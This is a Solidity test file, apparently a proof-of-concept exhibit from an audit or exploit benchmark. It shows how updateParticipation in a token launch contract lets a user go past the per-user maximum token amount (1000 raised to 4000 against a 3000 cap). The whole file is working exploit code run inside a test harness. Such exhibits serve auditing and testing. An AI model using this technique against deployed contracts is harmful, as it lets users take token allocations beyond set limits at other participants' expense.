// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_252_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(user1);

        _setupGroupAndPrice();
        _participate();
        bool ok = _attackUpdate();

        assertTrue(ok, "bypass failed");
        ParticipationInfo memory info = launch.getParticipationInfo(bytes32("newPart"));
        assertGt(info.tokenAmount, 3000e18, "max not bypassed");
        assertEq(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, testUserId),
            2500e18,
            "userTokens not updated with currency amount"
        );
    }

    function _setupGroupAndPrice() private {
        _setupLaunchGroup();
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 0.5e18, isEnabled: true})
        );
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user1);
        currency.approve(address(launch), 2000e18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _attackUpdate() private returns (bool) {
        UpdateParticipationRequest memory ureq = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: bytes32("newPart"),
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 4000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory usig = _signRequest(abi.encode(ureq));
        bytes memory data = abi.encodeWithSelector(Launch.updateParticipation.selector, ureq, usig);

        vm.startPrank(user1);
        bool ok = _bypass("updateParticipation beyond maxTokenAmountPerUser", address(launch), data);
        vm.stopPrank();
        return ok;
    }
}
